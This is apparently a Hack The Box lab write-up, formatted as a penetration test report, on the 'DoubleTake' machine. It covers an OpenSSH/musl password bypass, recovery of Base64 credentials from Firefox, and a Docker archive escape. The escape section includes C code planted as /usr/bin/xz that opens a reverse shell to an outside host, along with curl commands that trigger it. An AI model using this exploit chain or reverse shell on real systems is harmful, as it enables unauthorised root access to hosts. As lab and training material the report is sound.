---
title: "Security Assessment: DoubleTake (Hack The Box) — Penetration Testing Report"
published: true
description: "Penetration testing report for DoubleTake (Hack The Box), covering CVE-2026-123158 (OpenSSH musl crypt() bypass), Firefox credential recovery, and CVE-2026-41567 (Docker 29.5.0 archive decompression escape)."
tags: cybersecurity, hackthebox, pentesting, infosec
series: "HackTheBox Enterprise Assessments"
---

# Security Assessment Report: DoubleTake

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green.png?style=for-the-badge&logo=hackthebox) ![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen.png?style=for-the-badge) ![OS](https://img.shields.io/badge/OS-Linux-blue.png?style=for-the-badge) ![Standards](https://img.shields.io/badge/Standards-PTES%20%2F%20NIST%20SP%20800--115-purple.png?style=for-the-badge) ![Assessor](https://img.shields.io/badge/Assessor-araizcorp%20Security%20Labs-blue?style=for-the-badge)

**Technical Security Assessment & Penetration Testing Report** conducted on **DoubleTake** (Hack The Box), executed in accordance with **PTES** and **NIST SP 800-115** methodologies.

> **Associated Exploit Research:**
> - **Initial Access PoC (`CVE-2026-123158`):** [GitHub: araizcorp/CVE-2026-123158-SALTPHANTOM-SSH](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH)
> - **Full Writeup Repository:** [araizcorp/araizcorp-writeups (`hackthebox/doubletake`)](https://github.com/araizcorp/araizcorp-writeups/tree/main/hackthebox/doubletake)

---

## 1. Executive Summary

* **Risk Rating:** `CRITICAL`
* **Initial Access:** OpenSSH 10.6p1 / `musl` `crypt()` authentication bypass (`CVE-2026-123158`) against locked account `alpine`.
* **Lateral Movement:** Base64 credentials recovered from `/home/alpine/.mozilla/firefox/zentara.default/logins.json` (`bob:CorrectHorseBatteryStaple`).
* **Privilege Escalation:** Docker 29.5.0 archive decompression binary resolution flaw (`CVE-2026-41567`) via `/deploy`, replacing `/usr/bin/xz` to execute code as host `root`.

---

## 2. Reconnaissance & Foothold (`CVE-2026-123158`)

```bash
nmap -p- --min-rate=2000 -T4 10.129.248.123
nmap -sV -sC -p 22,80 10.129.248.123
```

Port `22/tcp` exposes `OpenSSH 10.6` on a `musl`-based Alpine container, and port `80/tcp` exposes `nginx 1.24.0` with HTTP Basic Auth (`realm=Zentara`).

Sending a **300-byte** password for `alpine` causes `musl`'s `crypt()` to return `"*"`, matching the locked `/etc/shadow` field across two attempts on the same SSH connection:

```bash
python3 saltphantom_ssh.py 10.129.248.123 -p 22 -u alpine -i
```

---

## 3. Lateral Movement (`bob`)

```bash
find ~ -name logins.json
# /home/alpine/.mozilla/firefox/zentara.default/logins.json
echo Ym9i | base64 -d
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d
ssh bob@10.129.248.123
```

---

## 4. Container Escape (`CVE-2026-41567`)

The `Zentara` `/deploy` endpoint forwards uploaded archives to Docker's `PUT /containers/{id}/archive`. Docker through `29.5.0` resolves `xz` from the container's overlay filesystem and runs it as host `root`:

```bash
cat > xz.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/10.10.15.128/4444 0>&1", NULL);
    return 1;
}
EOF
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin && cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..

curl -u bob:CorrectHorseBatteryStaple -F 'archive=@plant.tar' -F 'workspace=/' http://10.129.248.123/deploy
echo x > t && tar cf - t | xz > trigger.tar.xz
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy
```

---

## 5. Remediation

1. **OpenSSH / musl (`CVE-2026-123158`):** Update `musl` and OpenSSH so oversized passwords are rejected and `crypt()` fallback outputs never match locked shadow entries.
2. **Docker (`CVE-2026-41567`):** Upgrade Docker beyond `29.5.0` so archive decompression binaries are resolved strictly from trusted host paths.
3. **Credential Hygiene:** Remove plaintext/Base64 credential caches from container images.
